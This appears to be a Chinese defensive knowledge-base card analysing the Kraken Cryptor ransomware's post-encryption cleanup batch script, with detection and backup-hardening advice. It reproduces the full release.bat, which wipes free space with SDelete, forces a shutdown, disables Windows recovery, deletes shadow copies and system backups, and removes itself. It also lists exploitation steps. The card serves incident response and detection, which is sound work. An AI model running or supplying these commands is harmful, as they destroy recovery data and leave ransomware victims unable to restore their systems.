---
id: defense-incident-response-ransomware-post-encryption-sdelete-wipe-cleanup
title: 勒索加密后的收尾反取证脚本：写 EulaAccepted 注册表让 SDelete 免弹窗，sdelete -c -z 覆写空闲空间阻断文件雕刻恢复，shutdown /S /F /T 300 定时强制关机、bcdedit 禁用恢复、wbadmin/wmic/vssadmin 删系统状态备份与卷影，最后 del sdelete.exe 与脚本自身
type: scenario
domain: defense
path: defense/incident-response
technique: ransomware-post-encryption-sdelete-freespace-wipe-antirecovery
tags:
- ransomware
- windows
- sdelete
- anti-forensics
- bcdedit
- vssadmin
- wbadmin
- wmic
- shadow-copy
- shutdown
- incident-response
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1406
  verified_at: '2026-12-20T05:16:32+08:00'
  notes: '已对照原文与截图12（release.bat 脚本，:: [Version 1.6]）逐行核对：REG ADD EulaAccepted、sdelete.exe -c -z C: 与 -z D:/E:、shutdown /S /F /T 300 /C、bcdedit recoveryenabled No / bootstatuspolicy ignoreallfailures、wbadmin DELETE SYSTEMSTATEBACKUP -keepVersions:0、wmic SHADOWCOPY DELETE、vssadmin delete shadows /All、del sdelete.exe 与 release.bat 均与卡内 PoC 一致；正文另述使用 SDelete 与 EulaAccepted 注册表。注：原文正文称 300s 后『重启系统』，截图脚本实为 shutdown /S（关机），卡按脚本写『强制关机』无误；-c/-z 含义为 SDelete 公开文档语义。未设 affected_versions。'
url: /docs/defense/incident-response/defense-incident-response-ransomware-post-encryption-sdelete-wipe-cleanup/
draft: false
kb_aliases:
- Kraken Cryptor 收尾脚本
- Kraken release.bat
- SDelete 空闲空间擦除
- sdelete -c -z 防恢复
- EulaAccepted 注册表
- 加密后反取证批处理
- 加密完成后清理脚本
- 空闲空间覆写 文件雕刻
- 定时强制关机 shutdown /T 300
---

## 一句话结论

勒索软件在文件加密完成后会执行一个收尾批处理脚本（Kraken Cryptor v1.6 为 `C:\ProgramData\release.bat`）：先写 `HKCU\Software\Sysinternals\SDelete\EulaAccepted=1` 让 Sysinternals SDelete 免 EULA 弹窗，再用 `sdelete -c -z C:`（D:/E: 用 `-z`）覆写各盘空闲空间，并 `shutdown /S /F /T 300` 定时强制关机、`bcdedit` 禁用系统恢复并忽略所有启动失败、`wbadmin` + `wmic` + `vssadmin` 删除系统状态备份与卷影副本，最后 `del` 掉 `sdelete.exe` 和脚本自身，使加密后的数据难以通过卷影/备份/删除恢复与文件雕刻找回。

## 原理

- **空闲空间残留**：加密只改写文件现有簇；此前被删除的副本、临时文件、旧版本仍留在磁盘未分配空间（空闲簇/slack）里，取证人员可用文件雕刻（file carving）或删除恢复取出明文。SDelete 的卷级模式 `-c`（Clean free space）与 `-z`（Zero free space）会清理/用 0 覆写卷的空闲空间，使从空闲空间恢复原文件失效（`-z` 原本是为虚拟磁盘优化设计的清零开关，被借来抹除痕迹）。
- **免交互 EULA**：SDelete 首次运行会弹出 EULA 确认框并阻塞等待；脚本先 `REG ADD "HKEY_CURRENT_USER\Software\Sysinternals\SDelete"` 建键，再写入 `EulaAccepted`（REG_DWORD=1），之后 sdelete 可无人值守执行。
- **删回滚点**：`vssadmin delete shadows /All`、`wmic SHADOWCOPY DELETE` 删卷影副本，`wbadmin DELETE SYSTEMSTATEBACKUP -keepVersions:0` 删系统状态备份，Windows 自带的卷影/备份还原通道被封死。
- **禁恢复环境**：`bcdedit /set {default} recoveryenabled No` 关闭系统恢复（WinRE），`bootstatuspolicy ignoreallfailures` 让启动失败时也不自动进入恢复环境。
- **定时强制关机**：`shutdown /S /F /T 300 /C "..."` 5 分钟后强制关机，并把注释伪装成维护中断通知，压缩受害者与应急人员的响应窗口。
- **自清**：脚本结束时 `del C:\ProgramData\sdelete.exe`、`del C:\ProgramData\release.bat`，不留下工具与脚本。
- **前提**：`bcdedit`、`wbadmin`、`vssadmin`、`shutdown` 都是高权限操作，脚本依赖攻击者已取得的本地管理员/SYSTEM 权限，属于加密之后的防恢复动作而非提权漏洞。

## 触发条件

- 攻击者已取得 Windows 主机的管理员/SYSTEM 权限，勒索加密器已运行；
- 主机允许 `sdelete.exe` 在 `C:\ProgramData\` 运行，且未对 `bcdedit`/`vssadmin`/`wmic`/`wbadmin`/`shutdown` 做应用白名单或 EDR 拦截；
- 卷影副本与系统状态备份位于本机可删位置，且未做离线/不可变备份；
- 攻击者能在加密完成后继续执行脚本（未在加密阶段被隔离）。

## 利用步骤

1. 完成文件加密；
2. 将 `sdelete.exe` 与 `release.bat` 放到 `C:\ProgramData\`；
3. 执行 `release.bat`：写 SDelete EULA 注册表 → 对 C:/D:/E: 运行 sdelete 清理空闲空间 → 设置 300 秒后强制关机 → bcdedit 禁用恢复 → 删除系统状态备份与卷影 → 删除 `sdelete.exe` 与脚本。

## PoC

Kraken Cryptor v1.6 样本的收尾脚本 release.bat（仅作检测与复盘，勿在真实主机执行）：

```bat
:: [Version 1.6]
@echo off

REM [Microsoft Sysinternals Eula Accepted]
REG ADD "HKEY_CURRENT_USER\Software\Sysinternals\SDelete"
REG ADD "HKEY_CURRENT_USER\Software\Sysinternals\SDelete" /v EulaAccepted /t REG_DWORD /d 1 /f

REM [Wipe Drives Free Space]
cmd.exe /c C:\ProgramData\sdelete.exe -c -z C:
cmd.exe /c C:\ProgramData\sdelete.exe -z D:
cmd.exe /c C:\ProgramData\sdelete.exe -z E:

REM [Start SYSTEM Shutdown Timer]
shutdown /S /F /T 300 /C "Unexpected shutdown due to maintenance break."

REM [Disable Safe Boot]
bcdedit /set {default} recoveryenabled No
bcdedit /set {default} bootstatuspolicy ignoreallfailures

REM [Delete Backups]
wbadmin DELETE SYSTEMSTATEBACKUP -keepVersions:0
wmic SHADOWCOPY DELETE
vssadmin delete shadows /All

REM [Delete Temp Files]
del C:\ProgramData\sdelete.exe
del C:\ProgramData\release.bat
```

## 变体与关联

- 关联：[[defense-incident-response-ransomware-pre-encryption-cleanup]]（加密前的勒索前置清理：wevtutil 清日志、停数据库服务、删备份/禁恢复/关防火墙；本卡是其“加密后收尾”阶段，新增 SDelete 空闲空间覆写、EulaAccepted 免弹窗与定时关机）
- 关联：[[code-analysis-reverse-windows-snake4444-ransomware-string-decrypt-bat-antiforensics]]（同类样本临时 BAT 反取证：vssadmin 删卷影、清 RDP 历史与事件日志、自删）
- 关联：[[defense-incident-response-wannacry-behavior-chain-attack-mapping]]（删除卷影/备份的勒索行为链）
- 变体：其它家族可能只 `vssadmin delete shadows /all /quiet` / `wmic shadowcopy delete` 而不做空闲空间覆写；SDelete 可加 `-p <次数>` 多次覆写、`-s` 递归子目录；`shutdown` 可改为 `-r` 重启或更长延迟。

## 检测与防御

- **检测**：`C:\ProgramData\sdelete.exe`（或其它非常规路径的 sdelete.exe）与进程树 `cmd.exe → sdelete.exe -c -z`/`-z`；非安装场景下 `HKCU\Software\Sysinternals\SDelete` 的 `EulaAccepted` 被写入；短时间内连现 `bcdedit ... recoveryenabled No`、`bcdedit ... bootstatuspolicy ignoreallfailures`、`wbadmin delete systemstatebackup -keepversions:0`、`wmic shadowcopy delete`、`vssadmin delete shadows /all`、`shutdown /S /F /T 300 /C`；`release.bat` 的 `del sdelete.exe`/`del release.bat` 自清。
- **防御**：EDR/AppLocker/WDAC 拦截或告警 `sdelete -c -z`、`vssadmin delete shadows`、`wbadmin delete`、`wmic shadowcopy delete`、`bcdedit` 修改恢复项；把卷影副本与系统状态备份放到离线/不可变存储（独立账户、网络路径）；启用受控文件夹访问；日志与 Sysmon 遥测实时外发，避免被告警后被关机清场；一旦发现空闲空间覆写，应立即停止写入、对磁盘做取证镜像，并优先从离线备份恢复。
